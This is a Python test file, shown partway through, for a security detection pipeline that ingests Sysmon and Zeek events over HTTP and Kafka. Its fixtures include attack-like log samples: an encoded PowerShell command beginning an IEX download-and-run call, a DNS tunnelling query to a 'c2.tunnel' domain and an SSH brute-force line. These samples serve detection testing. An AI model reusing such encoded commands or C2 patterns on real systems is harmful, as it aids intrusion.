        _normalize("auth", _auth_syslog("Failed password for invalid user oracle from 198.51.100.80 port 51200 ssh2")),
    ]

    async def _verify_parity() -> None:
        for ev in multi_source_events:
            snap = copy.deepcopy(ev)
            f1 = extractor.extract_features(ev)
            f2 = extractor.extract_features(ev)
            assert ev == snap
            assert f1 == f2
            assert set(f1.keys()) == {"categorical", "network", "process", "file", "dns", "temporal"}
            assert "behavioral" not in f1
            assert "time_since_last_event_from_host" not in f1["temporal"]
            assert f1["file"]["hash_known_malware"] is None
            assert isinstance(f1["categorical"]["severity"], int)
            assert isinstance(f1["temporal"]["is_business_hours"], bool)

            sync_out = engine.evaluate_event_outcome(ev, features=f1)
            async_out = await engine.evaluate_event_outcome_async(ev, features=f1)
            proto_list = await engine.evaluate(ev, f1)
            assert len(sync_out.results) == len(async_out.results) == len(proto_list)
            for s, a, p in zip(sync_out.results, async_out.results, proto_list):
                assert s.detector_id == a.detector_id == p["detector_id"]
                assert s.rule_metadata == a.rule_metadata == p["rule_metadata"]
                assert s.explanation_data == a.explanation_data == p["explanation_data"]
                assert s.feature_snapshot == a.feature_snapshot

    asyncio.run(_verify_parity())

    # Reject malformed/non-UTC/ineligible inputs explicitly without fabricating values
    with pytest.raises(FeatureExtractionError):
        extractor.extract_features({"event_id": "x", "source": "sysmon", "event_category": "process", "event_type": "process.create", "host": "h1", "severity": 1, "timestamp": "2026-12-05T10:00:00"})
    with pytest.raises(FeatureExtractionError):
        extractor.extract_features({"event_id": "x", "source": "unknown_src", "event_category": "process", "event_type": "process.create", "host": "h1", "severity": 1, "timestamp": "2026-12-05T10:00:00Z"})

    # Retained unsupported dependencies fail explicitly / remain unmapped
    with pytest.raises(SigmaUnsupportedRuleError):
        parse_sigma_rule_yaml("title: Zeek Notice Unmapped\nlogsource:\n  product: zeek\n  service: notice\ndetection:\n  sel:\n    action: 'a'\n  condition: sel\n")
    with pytest.raises(SigmaUnsupportedRuleError):
        parse_sigma_rule_yaml("title: Linux SU Unmapped\nlogsource:\n  product: linux\n  service: su\ndetection:\n  sel:\n    action: 'su_success'\n  condition: sel\n")
    for unmapped in ("conn_state", "history", "orig_bytes", "resp_bytes", "note", "msg", "StartAddress", "StartModule", "StartFunction"):
        assert unmapped not in AUTOSOC_SIGMA_FIELD_MAP


def test_day42_http_and_kafka_pipeline_disabled_and_optin_e2e_and_week7_contract_readiness() -> None:
    """
    Isolated full-pipeline E2E verification across HTTP and Kafka ingestion paths plus
    Week 7 AlertGenerator interface-readiness assessment (zero schema modifications).
    """
    # 1. Confirm default disabled state before & outside scoped override
    assert Settings(_env_file=None).SIGMA_DETECTION_ENABLED is False
    assert resolve_safe_runtime_detection_hook(Settings(_env_file=None)) is None
    assert inspect.signature(IngestionService.ingest_envelope).parameters["detection_hook"].default is None
    assert inspect.signature(KafkaIngestionBridge.__init__).parameters["detection_hook"].default is None
    assert kafka_ingestion_bridge._detection_hook is None

    # 2. HTTP ingestion disabled by default -> 0 DetectionResult rows created
    mem_disabled = InMemoryDetectionResultsSession()
    app_disabled = create_app()

    async def _db_disabled():
        yield mem_disabled

    app_disabled.dependency_overrides[get_db] = _db_disabled
    now_utc = datetime.now(timezone.utc)
    recent_iso = (now_utc - timedelta(seconds=10)).strftime("%Y-%m-%dT%H:%M:%S.000Z")
    ingest_iso = now_utc.strftime("%Y-%m-%dT%H:%M:%S.000Z")
    ps_xml = _sysmon_process_create_xml(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA= --token=Day42SecretToken",
    ).replace("2026-12-05T15:34:00.000Z", recent_iso)
    ps_env = {
        "ingestion_id": str(uuid4()),
        "source_type": "sysmon",
        "sensor_id": "day42-sensor-http",
        "ingest_time": ingest_iso,
        "raw_hash": compute_raw_hash(ps_xml),
        "raw_payload": ps_xml,
    }
    try:
        with TestClient(app_disabled) as c_dis:
            st_dis = c_dis.get("/api/v1/detections/rules/sigma/status")
            assert st_dis.status_code == 200 and st_dis.json()["runtime_enabled"] is False
            r_dis = c_dis.post("/api/v1/events/ingest", json=ps_env)
            assert r_dis.status_code == 201
            assert mem_disabled.detection_result_rows == []
    finally:
        app_disabled.dependency_overrides.clear()

    # 3. Scoped temporary opt-in runtime test (restored immediately afterwards)
    mem_optin = InMemoryDetectionResultsSession()
    optin_cfg = SigmaConfig(enabled=True, fail_on_invalid_rules=True)
    optin_hook = resolve_safe_runtime_detection_hook(config=optin_cfg)
    assert isinstance(optin_hook, DetectionResultPipelineService)

    app_optin = create_app()

    async def _db_optin():
        yield mem_optin

    from app.api.v1.endpoints.events import get_detection_hook

    app_optin.dependency_overrides[get_db] = _db_optin
    app_optin.dependency_overrides[get_detection_hook] = lambda: optin_hook

    ps_opt_xml = _sysmon_process_create_xml(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        f"powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA= --token=Day42SecretToken --nonce={uuid4().hex[:8]}",
    ).replace("2026-12-05T15:34:00.000Z", recent_iso)
    ps_opt_env = {
        "ingestion_id": str(uuid4()),
        "source_type": "sysmon",
        "sensor_id": "day42-sensor-http-optin",
        "ingest_time": ingest_iso,
        "raw_hash": compute_raw_hash(ps_opt_xml),
        "raw_payload": ps_opt_xml,
    }

    zeek_raw = _zeek_json(
        "dns",
        {
            "ts": now_utc.timestamp() - 10.0,
            "uid": f"D42K1-{uuid4().hex[:8]}",
            "query": "84f1c9a2e4b8d103.c2.tunnel",
            "qtype_name": "NULL",
        },
    )
    zeek_env = {
        "ingestion_id": str(uuid4()),
        "source_type": "zeek",
        "sensor_id": "day42-sensor-kafka",
        "ingest_time": ingest_iso,
        "raw_hash": compute_raw_hash(zeek_raw),
        "raw_payload": zeek_raw,
    }

    async def _run_kafka_and_failopen() -> None:
        producer = RecordingKafkaProducer()
        consumer = FakeKafkaConsumer()
        norm_svc = NormalizationService()
        bridge = KafkaIngestionBridge(
            kafka=KafkaService(producer_factory=lambda _c: producer),
            ingestion_service=IngestionService(dedup_cache=None),
            normalization_service=norm_svc,
            detection_hook=optin_hook,
            session_factory=lambda: _Ctx(mem_optin),
        )
        kafka_contract = RawKafkaMessageContract(
            topic=KafkaTopic.RAW_ZEEK,
            partition_key=build_kafka_message_key(
                sensor_id=zeek_env["sensor_id"],
                source_type="zeek",
                raw_hash=zeek_env["raw_hash"],
                ingestion_id=zeek_env["ingestion_id"],
            ),
            envelope=IngestionEnvelope(**zeek_env),
            correlation=KafkaCorrelationMetadata(
                correlation_id="corr-day42-kafka",
                ingestion_id=zeek_env["ingestion_id"],
                source_type="zeek",
                sensor_id=zeek_env["sensor_id"],
                raw_hash=zeek_env["raw_hash"],
                ingest_time=zeek_env["ingest_time"],
                pipeline_stage="ingestion",
            ),
        )
        assert kafka_contract.topic == KafkaTopic.RAW_ZEEK
        msg = FakeKafkaMessage(
            topic=KafkaTopic.RAW_ZEEK.value,
            value=kafka_contract.envelope.model_dump_json().encode("utf-8"),
        )
        res = await bridge.process_message(msg, consumer=consumer)
        assert res.outcome == "persisted" and res.committed is True

        # Fault isolation check: failing detection hook must NOT break HTTP/Kafka event ingestion
        class _BrokenHook:
            async def process_normalized_event(self, session: Any, norm_row: Any) -> Dict[str, Any]:
                raise RuntimeError("Simulated Day 42 detection failure")

        broken_bridge = KafkaIngestionBridge(
            kafka=KafkaService(producer_factory=lambda _c: producer),
            ingestion_service=IngestionService(dedup_cache=None),
            normalization_service=norm_svc,
            detection_hook=_BrokenHook(),
            session_factory=lambda: _Ctx(mem_optin),
        )
        fail_env = dict(zeek_env, ingestion_id=str(uuid4()), sensor_id="day42-failopen-kafka")
        fail_msg = FakeKafkaMessage(
            topic=KafkaTopic.RAW_ZEEK.value,
            value=json.dumps(fail_env).encode("utf-8"),
        )
        fail_res = await broken_bridge.process_message(fail_msg, consumer=consumer)
        assert fail_res.outcome == "persisted" and fail_res.committed is True

    class _Ctx:
        def __init__(self, sess: InMemoryDetectionResultsSession) -> None:
            self._s = sess

        async def __aenter__(self) -> InMemoryDetectionResultsSession:
            return self._s

        async def __aexit__(self, *_a: Any) -> bool:
            return False

    try:
        with TestClient(app_optin) as c_opt:
            r_http = c_opt.post("/api/v1/events/ingest", json=ps_opt_env)
            assert r_http.status_code == 201
            # Duplicate ingestion_id must be rejected cleanly with HTTP 409
            r_dup = c_opt.post("/api/v1/events/ingest", json=ps_opt_env)
            assert r_dup.status_code == 409

        asyncio.run(_run_kafka_and_failopen())

        # Verify expected detections persisted across both HTTP (1001) and Kafka (5001)
        assert any(r.detector_id == "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001" for r in mem_optin.detection_result_rows)
        assert any(r.detector_id == "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5001" for r in mem_optin.detection_result_rows)

        # Verify secret redaction & Week 7 dedup key computability from persisted DetectionResultRecord
        dedup_window_seconds = 300
        for rec in mem_optin.detection_result_rows:
            validate_detection_result_record_payloads(rec)
            assert "Day42SecretToken" not in json.dumps(rec.evidence)
            dto = to_detection_result_dto(rec)
            assert dto.detector_id and isinstance(dto.detector_id, str)
            assert dto.source_event_ref.host and isinstance(dto.source_event_ref.host, str)
            ts_str = rec.event_timestamp or dto.source_event_ref.timestamp
            ts_epoch = datetime.fromisoformat(ts_str.replace("Z", "+00:00")).timestamp()
            bucket = math.floor(ts_epoch / dedup_window_seconds)
            dedup_hash = hashlib.sha256(
                f"{dto.detector_id}{dto.source_event_ref.host}{bucket}".encode("utf-8")
            ).hexdigest()
            assert len(dedup_hash) == 64
            norm_match = next(
                n for n in mem_optin.normalized_rows if n.event_id == rec.source_event_id
            )
            cand = sigma_result_to_detection_candidate(dto, norm_match, rule_metadata=rec.rule_metadata)
            assert cand.rule_id == dto.detector_id
    finally:
        app_optin.dependency_overrides.clear()

    # Confirm disabled-by-default remains intact after scoped test override
    assert Settings(_env_file=None).SIGMA_DETECTION_ENABLED is False
